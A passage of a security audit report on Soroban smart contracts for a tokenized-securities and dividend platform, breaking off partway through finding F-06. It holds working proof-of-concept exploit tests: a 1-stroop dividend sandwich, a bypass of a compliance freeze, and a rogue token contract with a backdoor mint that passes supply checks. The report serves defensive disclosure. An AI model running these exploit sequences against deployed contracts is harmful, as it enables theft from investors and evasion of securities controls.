# Security Review of the Five Soroban Contracts

- **Repository:** `forever8896/dvdnd`
- **Audited Commit:** `a519c23` (`main`)
- **Review Date:** `2026-12-17`
- **Tracking Issue:** #12
- **Scope:**
  - `contracts/contracts/offering/src/lib.rs`
  - `contracts/contracts/vault/src/lib.rs`
  - `contracts/contracts/timelock/src/lib.rs`
  - `contracts/contracts/registry/src/lib.rs`
  - `contracts/contracts/gate/src/lib.rs` (+ `src/fixtures/residence.rs`)
  - `circuits/residence.circom`
  - `scripts/testnet/{council.sh,council-invoke.sh,deploy.sh,demo-company.sh,timelock.sh}`

---

## Executive Summary

An independent code and invariant review of the five Soroban contracts, the Groth16 residence circuit, and the deployment/governance scripts identified **15 findings**: **3 Critical**, **3 High**, **6 Medium**, **2 Low**, and **1 Informational**.

All **12 Critical, High, and Medium findings** have been filed as individual GitHub issues (#45–#56) and verified with **16 executable Soroban Rust unit tests** (`soroban-sdk 28.0.0`, `rustc 1.94.1`) running strictly in Soroban's local in-memory test environment (`Env::default()`). Live testnet governance wiring was additionally verified on-chain against Stellar Testnet RPC and Horizon at ledger `6,303,665`.

- **Executable PoC branch:** https://github.com/pnthuc/dvdnd/tree/poc/security-review-2026-12-17
- **Passing CI verification run (73/73 contract tests, `cargo fmt --check`, `clippy -D warnings`, WASM builds, circuits, app):** https://github.com/pnthuc/dvdnd/actions/runs/49970608704

### Findings Summary

| ID | Severity | Required Privilege | Contract / Area | Title | Issue | Focus Area |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **F-01** | **Critical** | Unprivileged (1 stroop USDC) | `vault` | Permissionless `distribute()` allows 1-stroop period rollover and dividend sandwiching | #45 | Vault accounting |
| **F-02** | **Critical** | Frozen holder (unprivileged) | `offering` | Compliance freeze is not persisted and can be bypassed via `authorize_holder()` or `claim_tokens()` | #46 | SAC admin / authorize |
| **F-03** | **Critical** | Verified/Active company owner | `offering`, `scripts/testnet` | Unverified SAC and unlocked classic issuer bypass fixed-supply and transfer restrictions | #47 | SAC admin / minting |
| **F-04** | **Medium** | Per-raise `compliance` account | `offering`, `vault` | Compliance `freeze_holder()` and `clawback()` can target the dividend vault | #48 | SAC clawback / vault |
| **F-05** | **Medium** | Per-raise `compliance` account | `offering` | `unfreeze_holder()` authorizes arbitrary ineligible accounts past the holder cap | #49 | SAC authorize |
| **F-06** | **High** | Platform `verifier` hot key | `registry` | `verify()` can unsuspend a council-suspended company and overwrite signed agreement terms | #50 | Timelock / council |
| **F-07** | **High** | Platform `gate.admin` key / 2-of-3 council / Deployer | `timelock`, `gate`, `scripts/testnet` | Live `gate` admin bypasses timelock, missing `Timelock` `MIN`/`MAX` bounds, and out-of-date `deploy.sh` wiring | #51 | Timelock / council |
| **F-08** | **High** | Any existing raise holder | `offering` | Small Reg S or expired-attestation holders gain permanent 506(c) eligibility via `self_certify()` | #52 | SAC authorize / 506(c) |
| **F-09** | **Medium** | None (time / inactivity) | All 5 contracts | Short 14-day/120-day TTLs and unextended read-only entries require archival restoration during 365-day lock-ups and periods | #53 | Storage TTL & rent |
| **F-10** | **Medium** | Unprivileged (first claimer) | `vault` | Permissionless `start_period()` lets the first primary claimer capture 100% of Period 1 dividends | #54 | Vault accounting |
| **F-11** | **Medium** | Unprivileged investor / company owner | `offering` | Zero-token rounding truncation burns small investor USDC and panics lock-up claims | #55 | Offering minting |
| **F-12** | **Medium** | Unprivileged investor (`revoke`/past-`now`); `gate.admin` (`set_vk`) | `gate`, `circuits` | Pre-registration `revoke()` is ineffective, past-`now` tolerance extends expired credentials, and `check_vk` accepts degenerate keys | #56 | Gate / ZK |
| **F-13** | **Low** | Unprivileged | `vault` | Cumulative rounding dust is stranded in `vault` and zero-balance callers persist zombie `Position` entries | Report only | Vault accounting / storage |
| **F-14** | **Low** | Per-raise `compliance` / Unprivileged / Suspended owner | `offering` | Compliance deadlock on frozen vault-locked holders, `authorize_holder()` works on non-succeeded raises, and suspended companies can still finalize open raises | Report only | Offering / compliance |
| **F-15** | **Informational** | Company owner / `gate.admin` / Unprivileged | `offering`, `gate`, `vault` | Unchecked `deadline + REG_D_LOCKUP_SECS`, no duplicate-leaf check in `gate.add_credential`, and `vault` does not reject `token == usdc` | Report only | Hardening |

---

## Focus-Area Coverage Matrix

Each of the five focus areas listed in #12 is summarized below before the detailed findings:

### 1. `offering` as the Share Token's SAC Admin (Minting, Authorize, Clawback)
- **Minting invariant (`claim_tokens`):** Inside `offering` itself, `sac.mint` is called exclusively in `claim_tokens` (`offering/src/lib.rs:538`), once per `Contribution`, and `Contribution` is removed before minting. However, the fixed-supply guarantee fails at the boundary: `open_raise` accepts any contract whose `admin()` returns `offering` (**F-03**), and `scripts/testnet/demo-company.sh` never locks the classic issuer account (`master_weight != 0`, not `AUTH_IMMUTABLE`), leaving classic Layer-1 minting and trustline authorization live (**F-03**). Small contributions can also round down to `0` minted tokens while paying the company (**F-11**).
- **Authorize paths:** `freeze_holder` does not persist freeze state, so frozen holders can self-unfreeze via `authorize_holder()` or `claim_tokens()` (**F-02**); `unfreeze_holder()` authorizes arbitrary ineligible accounts past `max_holders` (**F-05**); `check_eligible()` grants permanent 506(c) eligibility to `$1` Reg S / expired-verifier holders who call `self_certify()` (**F-08**); and `authorize_holder()` does not check `raise.state == RaiseState::Succeeded` (**F-14**).
- **Clawback paths:** `clawback()` and `freeze_holder()` do not block `holder == config.vault`, enabling vault insolvency and lock-up DoS (**F-04**). Conversely, when a holder's shares are locked in `vault` and their wallet is frozen, they cannot `unlock()` so compliance cannot claw back locked shares cleanly (**F-14**).

### 2. `timelock` + the 2-of-3 Council (Can Any Upgrade or Admin Change Skip the Delay?)
- **Contract WASM upgrades:** None of the five contracts expose `env.deployer().update_current_contract_wasm(...)`. On-chain WASM upgrades are impossible; upgrading requires deploying new contract instances and updating client configuration.
- **Live testnet `registry` & `offering` wiring (verified on-chain at ledger `6,303,665`):** Consistent with `ARCHITECTURE.md:103` and `/docs/governance`, the live testnet `registry` (`CCL5...Y2TZ`) and `offering` (`CCJC...SX5P`) **are** administered by `TIMELOCK` (`CCHX...GCGZ`, `proposer = COUNCIL`, `delay = 600s`). Live `registry` and `offering` admin calls do **not** currently skip the timelock delay.
- **Out-of-date deployment script (`scripts/testnet/deploy.sh`):** `deploy.sh:23, 42` still passes `--admin "$COUNCIL"` directly to `registry` and `offering` without deploying or wiring `Timelock` (**F-07**). Because `app/src/lib/config.ts:5` directs mainnet operators to `scripts/testnet/deploy.sh (STELLAR_NETWORK=mainnet)`, an unmodified fresh/mainnet deployment would omit `Timelock`.
- **Live paths that *do* skip the delay or weaken `Timelock`:**
  1. **`gate` is un-timelocked on-chain:** Verified at ledger `6,303,665` that live `gate` (`CBPU...DB7N`) has `Admin = GA2TYYT6HJ76EFLHAL5CXSDYAX3VND6XBTB6HLXHGQ4S3SMDWZYWDGS4` (the same single hot platform key as `registry.Verifier`), allowing instant `set_vk()` and `set_admin()` without `Timelock` or council (**F-07**).
  2. `registry::verify()` lets that single hot `verifier` key immediately revert a timelocked council `suspend()` (`Suspended -> Verified -> Active`) and overwrite signed agreement terms (**F-06**).
  3. `offering::set_raise_compliance()` changes per-raise compliance immediately in one step without delay (**F-07**).
  4. Verified on Horizon Testnet that live `COUNCIL` (`GAS3...ZWVV`) has `high_threshold = 2` (matching `council.sh:18-19`), letting any 2 of 3 signers rotate L1 council signers via `SetOptions` instantly without calling `Timelock.set_proposer` (**F-07**).
  5. `Timelock` itself allows `delay = 0` (instant execution) and `delay = u64::MAX` (permanent overflow bricking), ignores trailing args in `apply_own`, and never expires stale queued calls (**F-07**).

### 3. `gate` (Nullifier Handling, Root History, `eligible_until`, Revocation)
- **Verified sound:** Canonical scalar-field checks (`< r`) are properly enforced on `nullifier`, `scope`, and `leaf`; `Roots` only holds Poseidon outputs (`< r`); `address_hash` is genuinely constrained in the circuit (`address_hash_sq <== address_hash * address_hash`) and `VK_IC[4]` in `fixtures/residence.rs` is non-zero (`0x122e38dd...`).
- **Confirmed issues:** `revoke(investor)` only clears `Eligible(investor)` and cannot revoke unspent credentials (**F-12**); `now.abs_diff(ts) <= 600` combined with `until = now + ELIGIBILITY_PERIOD` ignores credential `expiry` and lets already-expired credentials register for 365 days (**F-12**); `check_vk()` accepts degenerate all-zero points (**F-12**); `ROOT_HISTORY = 30` is small under bursty onboarding and fixed `PLATFORM_SCOPE = 1` prevents annual renewal without re-issuance (**F-12**); `Eligible` TTL is 120 days vs 365-day `ELIGIBILITY_PERIOD` (**F-09**).

### 4. `vault` (Accounting Under Unusual Lock, Unlock, and Deposit Ordering)
- **Verified sound:** Per-token USDC isolation prevents a fake share token from draining another pool's USDC (`sum(owed) <= sum(deposited)` for each pool). Partial unlocks mid-period deduct `pending` before `active` without forfeiting prior settled `owed`. Re-calling `start_period()` after all active holders fully unlock preserves `PeriodStart` consistency for pending holders.
- **Confirmed issues:** Permissionless `distribute()` allows any holder with 1 stroop of USDC to force an immediate period rollover and sandwich company dividends with zero lock duration (**F-01**); permissionless `start_period()` lets the first primary-raise claimer capture 100% of Period 1 dividends (**F-10**); `offering::clawback` targeting `vault` breaks solvency (**F-04**); `PeriodStart` entries get a 14-day TTL and are never extended (**F-09**); rounding dust strands USDC and zero-balance `claim()` writes zombie `Position` entries (**F-13**); `token == usdc` is not rejected (**F-15**).

### 5. Storage TTL and Rent (Can Any Critical Entry Expire and Brick a Raise?)
- **Not permanently bricked (recoverable):** Across all five contracts, **zero `temporary()` storage entries** exist—every key is `instance()` or `persistent()`. Under Soroban state archival (Protocol 20+ / Protocol 23+ CAP-66), expired persistent and instance entries are **archived, not permanently deleted**, and can always be restored on-chain. No raise or locked balance is permanently unrecoverable due to TTL expiry alone.
- **Extra restore steps, fees, and broken unassisted client flows (**F-09**):** Four contracts (`offering`, `vault`, `timelock`, `registry`) use a **14-day** `TTL_EXTEND_TO` (`241,920` ledgers) despite **365-day** Reg D lock-ups and annual dividend periods; `gate` uses 30-day instance TTL and 120-day persistent TTL against a 365-day `ELIGIBILITY_PERIOD`. Archived **read-write (RW)** entries auto-restore in Protocol 23+ at extra fee cost, whereas archived **read-only (RO)** persistent entries (`vault::PeriodStart`, `offering::TokenRaise`/`Holder`/`SelfCertified`/`Attested`, `gate::Eligible`/`Nullifier`, `registry::Company` in `owner_if_active`) fail standard calls until a separate `RestoreFootprintOp` transaction is submitted (and `app/src/` currently implements no automatic `RestoreFootprintOp` flow). None of the five constructors bump instance TTL.

---

## Detailed Findings

### [F-01] Critical — Permissionless `Vault::distribute()` Allows 1-Stroop Period Rollover and Dividend Sandwiching

- **Issue:** #45
- **Required Privilege:** Unprivileged (any external account holding 1 stroop of USDC; attacker also locks share tokens to sandwich)
- **Location:** `contracts/contracts/vault/src/lib.rs:222-260`
- **Focus Area:** Vault accounting

#### Root Cause
`Vault::distribute(token, from, amount)` verifies only `from.require_auth()`, `amount > 0`, and `pool.active_total > 0`. It never checks whether `from` is authorized by the issuer/company, nor enforces a minimum period length or payout floor. Any external account holding **1 stroop** (`$0.0000001`) of USDC can trigger a period boundary:

```rust
// contracts/contracts/vault/src/lib.rs:237-245
let eligible = pool.active_total;
let paid_period = pool.period;
pool.acc += amount * SCALE / eligible;
pool.period += 1;
pool.active_total += pool.pending_total;
pool.pending_total = 0;
pool.total_distributed += amount;
pool.last_distribution = env.ledger().timestamp();
```

#### Impact
Completely defeats the vault's stated core invariant (*"locking right before a payout and selling right after earns nothing"*):
1. A loyal investor locks `100` shares for the entire Period 1.
2. Immediately before the company distributes `100 USDC`, an attacker locks `900` shares (`pending_from = 2`) and calls `distribute(share, attacker, 1)`.
3. Period 1 closes immediately with 1 stroop paid to the loyal holder; Period 2 opens immediately with `active_total = 1,000` (including the attacker's 900 shares).
4. The company's `distribute(share, company, 100 USDC)` now pays Period 2. The attacker claims **90 USDC**, unlocks all `900` shares in the next transaction, and reduces the loyal holder's payout from `100 USDC` to `10 USDC + 1 stroop`.
5. Repeated 1-stroop distributions also overwrite `pool.last_distribution` and create unbounded `DataKey::PeriodStart(token, period)` persistent entries.

#### Proof of Concept
Verified in `contracts/contracts/vault/src/test.rs` (`poc_f01_permissionless_distribute_sandwich_steals_dividend`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f01_permissionless_distribute_sandwich_steals_dividend() {
    let s = setup();
    let loyal = s.holder(100 * U);
    let flipper = s.holder(900 * U);
    // Give the attacker just 1 stroop ($0.0000001) of USDC.
    StellarAssetClient::new(&s.env, &s.usdc.address).mint(&flipper, &1);

    // Loyal holder locks for the entire period 1.
    s.vault.lock(&s.share, &loyal, &(100 * U));
    s.vault.start_period(&s.share);

    // Right before the company pays 100 USDC for period 1, the flipper locks
    // 900 shares and calls distribute(1) to advance to period 2 immediately.
    s.vault.lock(&s.share, &flipper, &(900 * U));
    s.vault.distribute(&s.share, &flipper, &1);
    assert_eq!(s.vault.pool(&s.share).period, 2);
    assert_eq!(s.vault.pool(&s.share).active_total, 1_000 * U);

    // Company distributes 100 USDC; flipper captures 90% and unlocks immediately.
    // Loyal receives 10 USDC plus the 1-stroop Period-1 dust distribution.
    s.vault.distribute(&s.share, &s.company, &(100 * U));
    assert_eq!(s.vault.claim(&s.share, &flipper), 90 * U);
    assert_eq!(s.vault.claim(&s.share, &loyal), 10 * U + 1);
    s.vault.unlock(&s.share, &flipper, &(900 * U));
    assert_eq!(s.share_balance(&flipper), 900 * U);
}
```

#### Suggested Fix
- Register a `distributor` (the company owner or an `offering`-registered pool manager) per share token when `offering::open_raise()` initializes the pool, and enforce `from == pool.distributor` in `distribute()` (and `start_period()`).
- Optionally allow a separate `donate()` / `top_up()` path if third-party contributions are ever desired without advancing `pool.period`.

---

### [F-02] Critical — Compliance Freeze Is Not Persisted and Can Be Bypassed via `authorize_holder()` or `claim_tokens()`

- **Issue:** #46
- **Required Privilege:** Frozen holder (unprivileged; or any caller for `release()` after lock-up)
- **Location:** `contracts/contracts/offering/src/lib.rs:526-557, 607-626, 630-647`
- **Focus Area:** `offering` as SAC admin (authorize paths)

#### Root Cause
`freeze_holder(raise_id, holder, reason)` calls `sac.set_authorized(&holder, &false)` and deletes `DataKey::LockupFrozen(raise_id, holder)` (`lib.rs:634-638`), but stores **no persistent `ComplianceFrozen` marker**. Because per-raise `compliance` (the company or transfer agent) does not control `gate.admin`, verifier attestations, or investor `SelfCertified` records, three bypass paths allow a compliance-frozen holder to regain authorization:

1. **`authorize_holder()` self-unfreeze (post-lockup):** A frozen holder calls `authorize_holder(raise_id, self)`. `check_eligible()` still succeeds (their `gate` registration or 506(c) `Holder + SelfCertified` record is untouched), `count_holder()` returns early because `DataKey::Holder` already exists, and line 619 calls `sac.set_authorized(&holder, &true)`.
2. **`claim_tokens()` unfreeze (post-lockup):** If compliance freezes an investor after `invest()` / `finalize()` but before `claim_tokens()`, line 537 unconditionally calls `sac.set_authorized(&investor, &true)` without checking freeze status or current eligibility.
3. **`claim_tokens()` during lock-up re-arms `release()`:** If compliance freezes an investor during lock-up before they claim, `claim_tokens()` removes nothing and re-writes `DataKey::LockupFrozen(raise_id, investor) = true` (`lib.rs:543-547`). Once `lockup_until` arrives, anyone calling `release()` lifts the compliance freeze.

#### Impact
Any holder frozen under a court order, sanctions match, or residency revocation can unilaterally unfreeze their own share token wallet in a single transaction.

#### Proof of Concept
Verified in `contracts/contracts/offering/src/test.rs` (`poc_f02_compliance_freeze_bypassed_by_authorize_and_claim` and `poc_f02_claim_during_lockup_rearms_release_over_compliance_freeze`, both passing in CI run `49970608704`):

```rust
#[test]
fn poc_f02_compliance_freeze_bypassed_by_authorize_and_claim() {
    let s = setup();
    let mut terms = reg_s(&s);
    terms.lockup_until = DEADLINE + 1_000;
    let id = open(&s, 10 * USDC, 200 * USDC, &terms);
    let alice = investor(&s, 100 * USDC);
    let bob = investor(&s, 100 * USDC);
    s.offering.invest(&id, &alice, &(100 * USDC));
    s.offering.invest(&id, &bob, &(100 * USDC));
    s.offering.finalize(&id);

    // Path A: Alice claims after lock-up, compliance freezes her, Alice calls
    // authorize_holder() herself and immediately lifts the compliance freeze.
    s.env.ledger().set_timestamp(DEADLINE + 1_000);
    s.offering.claim_tokens(&id, &alice);
    let reason = soroban_sdk::String::from_str(&s.env, "Court freeze");
    s.offering.freeze_holder(&id, &alice, &reason);
    assert!(!s.share_sac.authorized(&alice));

    s.offering.authorize_holder(&id, &alice);
    assert!(s.share_sac.authorized(&alice));

    // Path B: Compliance freezes Bob BEFORE Bob claims tokens; claim_tokens()
    // unconditionally re-authorizes Bob's wallet and delivers unlocked tokens.
    s.offering.freeze_holder(&id, &bob, &reason);
    assert!(!s.share_sac.authorized(&bob));
    s.offering.claim_tokens(&id, &bob);
    assert!(s.share_sac.authorized(&bob));
    assert_eq!(s.share.balance(&bob), 100 * USDC);
}

#[test]
fn poc_f02_claim_during_lockup_rearms_release_over_compliance_freeze() {
    let s = setup();
    let mut terms = reg_s(&s);
    terms.lockup_until = DEADLINE + 1_000;
    let id = open(&s, 10 * USDC, 100 * USDC, &terms);
    let bob = investor(&s, 100 * USDC);
    s.offering.invest(&id, &bob, &(100 * USDC));
    s.offering.finalize(&id);

    let reason = soroban_sdk::String::from_str(&s.env, "Sanctions match");
    s.offering.freeze_holder(&id, &bob, &reason);
    assert!(!s.share_sac.authorized(&bob));

    // Bob claims during lock-up: claim_tokens re-sets LockupFrozen = true.
    s.offering.claim_tokens(&id, &bob);

    // After lock-up ends, anyone can call release() and lift the compliance freeze.
    s.env.ledger().set_timestamp(DEADLINE + 1_000);
    s.offering.release(&id, &bob);
    assert!(s.share_sac.authorized(&bob));
}
```

#### Suggested Fix
1. Add `DataKey::ComplianceFrozen(u32, Address)` set by `freeze_holder()` and removed **only** by `unfreeze_holder()`.
2. In `authorize_holder()` and `release()`, panic with a dedicated `Error::Frozen` (or `Error::NotEligible`) if `ComplianceFrozen(raise_id, holder)` exists.
3. In `claim_tokens()`, check `ComplianceFrozen(raise_id, investor)`: either reject the claim until unfrozen, or re-freeze immediately after minting/locking into the vault and **never** set `LockupFrozen` while `ComplianceFrozen` is active.

---

### [F-03] Critical — Unverified SAC and Unlocked Classic Issuer Bypass Fixed-Supply and Transfer Restrictions

- **Issue:** #47
- **Required Privilege:** Verified/Active company owner (untrusted with respect to fixed-supply and transfer-restriction invariants, which `offering` explicitly guarantees by code against the issuer)
- **Location:** `contracts/contracts/offering/src/lib.rs:347-354`, `scripts/testnet/demo-company.sh:21-27`
- **Focus Area:** `offering` as SAC admin (minting & fixed supply)

#### Root Cause
`offering` promises *"tokens are minted once, exactly for what was sold. There is no other mint path and no way to move the SAC admin, so supply is fixed by code"* (`offering/src/lib.rs:12-13`). Two independent flaws break this invariant:

1. **Arbitrary non-SAC contract accepted in `open_raise()`:** Lines 347–350 check only `sac.admin() == env.current_contract_address()`. A rogue active company can deploy a custom Soroban contract whose `admin()` returns `offering`, pass it to `open_raise()`, collect real USDC upon `finalize()`, and call any custom `backdoor_mint()` or unrestricted transfer function.
2. **Classic Stellar issuer account is never locked:** `scripts/testnet/demo-company.sh:21-27` sets `AUTH_REQUIRED | AUTH_REVOCABLE | AUTH_CLAWBACK_ENABLED` and calls `sac.set_admin(OFFERING)`, but **omits** `--master-weight 0` and `--set-immutable`. Under Stellar CAP-46, `sac.set_admin(OFFERING)` changes the SAC's Soroban admin address, while leaving the Layer-1 classic issuer key active lets the issuer execute classic `Payment` (unbounded minting), `SetTrustLineFlags` (authorizing non-eligible/US wallets past `max_holders`), and `SetOptions` (clearing `AUTH_REQUIRED` / `AUTH_REVOCABLE` / `AUTH_CLAWBACK_ENABLED`) completely outside `offering`.
3. **Pre-existing supply/trustlines are not checked:** Even with a genuine SAC, an issuer can pre-mint tokens or pre-authorize accounts before handing admin to `offering`.

#### Impact
An issuer can dilute primary investors without limit, deliver worthless non-SAC tokens in exchange for real USDC, or violate Reg S / Reg D 506(c) / §12(g) holder-cap compliance via classic Stellar operations.

#### Proof of Concept
On-chain custom contract bypass verified in `contracts/contracts/offering/src/test.rs` (`poc_f03_non_sac_token_bypasses_fixed_supply`, passing in CI run `49970608704`):

```rust
#[contract]
struct RogueToken;

#[contractimpl]
impl RogueToken {
    pub fn __constructor(env: Env, fake_admin: Address) {
        env.storage().instance().set(&symbol_short!("admin"), &fake_admin);
    }
    pub fn admin(env: Env) -> Address {
        env.storage().instance().get(&symbol_short!("admin")).unwrap()
    }
    pub fn set_authorized(_env: Env, _id: Address, _authorize: bool) {}
    pub fn trust(_env: Env, _id: Address) {}
    pub fn mint(env: Env, to: Address, amount: i128) {
        let prev: i128 = env.storage().persistent().get(&to).unwrap_or(0);
        env.storage().persistent().set(&to, &(prev + amount));
    }
    pub fn backdoor_mint(env: Env, to: Address, amount: i128) {
        let prev: i128 = env.storage().persistent().get(&to).unwrap_or(0);
        env.storage().persistent().set(&to, &(prev + amount));
    }
    pub fn balance(env: Env, id: Address) -> i128 {
        env.storage().persistent().get(&id).unwrap_or(0)
    }
}

#[test]
fn poc_f03_non_sac_token_bypasses_fixed_supply() {
    let s = setup();
    let rogue_id = s.env.register(RogueToken, (s.offering.address.clone(),));
    let rogue = RogueTokenClient::new(&s.env, &rogue_id);

    // open_raise accepts a custom contract that merely returns offering from admin().
    let id = s.offering.open_raise(
        &1,
        &rogue_id,
        &USDC,
        &(100 * USDC),
        &(100 * USDC),
        &DEADLINE,
        &reg_s(&s),
    );
    let a = investor(&s, 100 * USDC);
    s.offering.invest(&id, &a, &(100 * USDC));
    assert_eq!(s.offering.finalize(&id), RaiseState::Succeeded);

    // Company received real USDC and can mint unbounded shares outside offering.
    rogue.backdoor_mint(&s.company, &(1_000_000 * USDC));
    assert_eq!(rogue.balance(&s.company), 1_000_000 * USDC);
}
```

And in `scripts/testnet/demo-company.sh:21-27`, the issuer account is never locked:
```bash
stellar tx new set-options --network "$NETWORK" --source-account "$ISSUER" \
  --set-required --set-revocable --set-clawback-enabled --home-domain "${SITE_DOMAIN:-dvdnd.app}" >/dev/null
SHARE_SAC=$(asset_contract "$CODE:$(addr "$ISSUER")" "$ISSUER")
invoke "$SHARE_SAC" "$ISSUER" -- set_admin --new_admin "$OFFERING" >/dev/null
# Missing: --set-immutable and --master-weight 0 (with zero extra signers)
```

#### Suggested Fix
1. **Verify genuine SAC on-chain:** Accept serialized classic asset XDR in `open_raise()` and compute/deploy the canonical SAC address via `env.deployer().with_stellar_asset(serialized_asset).deployed_address()` (or require platform/verifier pre-registration of the SAC ID after verifying on Horizon that it is a true SAC).
2. **Lock the classic issuer permanently before opening:** After calling `sac.set_admin(OFFERING)`, execute `set-options --set-immutable --master-weight 0` (with zero other signers) on `$ISSUER`, and verify via Horizon/RPC before `registry::verify()` / raise approval that issuer `master_weight == 0`, `signers == []`, `flags == AUTH_REQUIRED | AUTH_REVOCABLE | AUTH_CLAWBACK_ENABLED | AUTH_IMMUTABLE`, and existing trustlines/supply are `0`.

---

### [F-04] Medium — Compliance `freeze_holder()` and `clawback()` Can Target the Dividend Vault

- **Issue:** #48
- **Required Privilege:** Per-raise `compliance` account (`raise.terms.compliance`, set by the issuing company at `open_raise()` — typically the company itself or its transfer agent)
- **Location:** `contracts/contracts/offering/src/lib.rs:363, 630-647, 671-687`
- **Focus Area:** SAC clawback / authorize + vault accounting

#### Severity Rationale
Lowered from **High** to **Medium** because exploitation requires the raise's privileged `compliance` account rather than an unprivileged caller. It remains **Medium** (rather than Low) because the blast radius is severe and irreversible: a single operational mistake (notably, `vault` appears as a top share-token holder in Horizon `/accounts?asset=...`, which the compliance console queries per `ARCHITECTURE.md:97`) or a compromised/rogue issuer compliance key permanently breaks vault share solvency or freezes the vault for every investor in the raise with no unlock path during lock-up.

#### Root Cause
`open_raise()` authorizes `config.vault` on the share SAC (`lib.rs:363`) so `vault` can custody locked share tokens. Although `clawback()`'s doc comment warns *"Tokens locked in the vault must be unlocked first"* (`lib.rs:670`), neither `freeze_holder()` nor `clawback()` checks `holder == config.vault`.

#### Impact
1. **Permanent vault insolvency:** Calling `clawback(raise_id, vault, amount, reason)` burns share tokens directly from the vault's SAC balance without reducing `Pool.active_total`, `Pool.pending_total`, or holder `Position` records. The vault holds fewer shares than its recorded liabilities (`share.balance(vault) < active_total + pending_total`), causing subsequent `vault.unlock()` calls to fail permanently.
2. **Global vault DoS:** Calling `freeze_holder(raise_id, vault, reason)` blocks all `vault.lock()`, `vault.unlock()`, and lock-up `claim_tokens()` transfers for every investor in the raise. During lock-up, even compliance cannot undo the freeze because `unfreeze_holder()` reverts with `Error::LockedUp`.

#### Proof of Concept
Verified in `contracts/contracts/offering/src/test.rs` (`poc_f04_compliance_freeze_and_clawback_target_vault`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f04_compliance_freeze_and_clawback_target_vault() {
    let s = setup();
    let mut terms = reg_s(&s);
    terms.lockup_until = DEADLINE + 1_000;
    let id = open(&s, 10 * USDC, 200 * USDC, &terms);
    let a = investor(&s, 100 * USDC);
    let b = investor(&s, 100 * USDC);
    s.offering.invest(&id, &a, &(100 * USDC));
    s.offering.invest(&id, &b, &(100 * USDC));
    s.offering.finalize(&id);

    s.offering.claim_tokens(&id, &a);
    assert_eq!(s.vault.locked(&s.share.address, &a), 100 * USDC);
    assert_eq!(s.share.balance(&s.vault.address), 100 * USDC);

    let reason = soroban_sdk::String::from_str(&s.env, "Vault target");
    // 1. Clawing back from vault leaves vault insolvent (40 balance < 100 locked).
    s.offering.clawback(&id, &s.vault.address, &(60 * USDC), &reason);
    assert_eq!(s.share.balance(&s.vault.address), 40 * USDC);
    assert_eq!(s.vault.locked(&s.share.address, &a), 100 * USDC);

    // 2. Freezing vault bricks Bob's lock-up claim and cannot be undone during lock-up.
    s.offering.freeze_holder(&id, &s.vault.address, &reason);
    assert!(!s.share_sac.authorized(&s.vault.address));
    assert!(s.offering.try_claim_tokens(&id, &b).is_err());
    assert_eq!(
        s.offering.try_unfreeze_holder(&id, &s.vault.address, &reason),
        Err(err(Error::LockedUp))
    );
}
```

#### Suggested Fix
Reject `holder == config(&env).vault || holder == env.current_contract_address()` with `Error::InvalidTerms` at the top of `freeze_holder()`, `unfreeze_holder()`, and `clawback()`.

---

### [F-05] Medium — `unfreeze_holder()` Authorizes Arbitrary Ineligible Accounts Past the Holder Cap

- **Issue:** #49
- **Required Privilege:** Per-raise `compliance` account (`raise.terms.compliance`, set by the issuing company at `open_raise()` — typically the company itself or its transfer agent)
- **Location:** `contracts/contracts/offering/src/lib.rs:650-666`
- **Focus Area:** `offering` as SAC admin (authorize paths)

#### Severity Rationale
Lowered from **High** to **Medium** because triggering `unfreeze_holder()` requires the raise's privileged `compliance` account rather than an unprivileged caller. It remains **Medium** because `compliance` is intended only to freeze/unfreeze/claw back holders within the raise's on-chain securities rules—not to act as an unrestricted trustline-authorization backdoor that bypasses `check_eligible()`, `max_holders` (§12(g)), prior-freeze checks, and `RaiseState::Succeeded`.

#### Root Cause
`unfreeze_holder(raise_id, holder, reason)` checks only `raise.terms.compliance.require_auth()`, non-empty `reason`, and `timestamp >= raise.terms.lockup_until`, then unconditionally calls `sac.set_authorized(&holder, &true)`. It never verifies that `holder` was previously frozen, is a recorded `DataKey::Holder`, meets `check_eligible()`, stays within `raise.terms.max_holders`, or that `raise.state == RaiseState::Succeeded`.

#### Impact
A raise's compliance account can authorize arbitrary ineligible (e.g., US or sanctioned) accounts on the share token SAC without incrementing `raise.holders`, bypassing both the securities exemption gate and the Exchange Act §12(g) holder cap.

#### Proof of Concept
Verified in `contracts/contracts/offering/src/test.rs` (`poc_f05_unfreeze_authorizes_ineligible_past_holder_cap`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f05_unfreeze_authorizes_ineligible_past_holder_cap() {
    let s = setup();
    let mut terms = reg_s(&s);
    terms.max_holders = 1;
    let id = open(&s, 10 * USDC, 100 * USDC, &terms);
    let a = investor(&s, 10 * USDC);
    s.offering.invest(&id, &a, &(10 * USDC));
    s.env.ledger().set_timestamp(DEADLINE);
    s.offering.finalize(&id);

    let ineligible = Address::generate(&s.env);
    assert_eq!(
        s.offering.try_authorize_holder(&id, &ineligible),
        Err(err(Error::NotEligible))
    );

    let reason = soroban_sdk::String::from_str(&s.env, "Override");
    s.offering.unfreeze_holder(&id, &ineligible, &reason);
    assert!(s.share_sac.authorized(&ineligible));
    assert_eq!(s.offering.raise(&id).holders, 1);
}
```

#### Suggested Fix
Require `DataKey::ComplianceFrozen(raise_id, holder)` (from **F-02**) and `DataKey::Holder(raise_id, holder)` to exist, require `raise.state == RaiseState::Succeeded`, and re-run `check_eligible(&env, &config, &raise, &holder, 0)` inside `unfreeze_holder()`.

---

### [F-06] High — `Registry::verify()` Can Unsuspend a Council-Suspended Company and Overwrite Signed Agreement Terms

- **Issue:** #50
- **Required Privilege:** Platform `verifier` hot key (`DVDND_ADMIN_SECRET`, single server key — lower privilege than the 2-of-3 timelocked council, yet able to override a council suspension and enable company owner agreement re-signing)
- **Location:** `contracts/contracts/registry/src/lib.rs:146-153, 157-186`
- **Focus Area:** `timelock` + 2-of-3 council

#### Root Cause
`Registry::verify(id, kyb_hash)` authenticates only the automated single-key `verifier` and unconditionally overwrites `company.status = Status::Verified` without checking `company.status == Status::Pending`.

#### Impact
1. **Council + timelock bypass:** If the 2-of-3 council suspends a fraudulent company through `Timelock` (`Status::Suspended`), the single hot key `verifier` can immediately call `verify(id, ...)` (`Suspended -> Verified`), allowing the owner to call `sign_agreement()` and return to `Status::Active` with zero council approval and zero timelock delay.
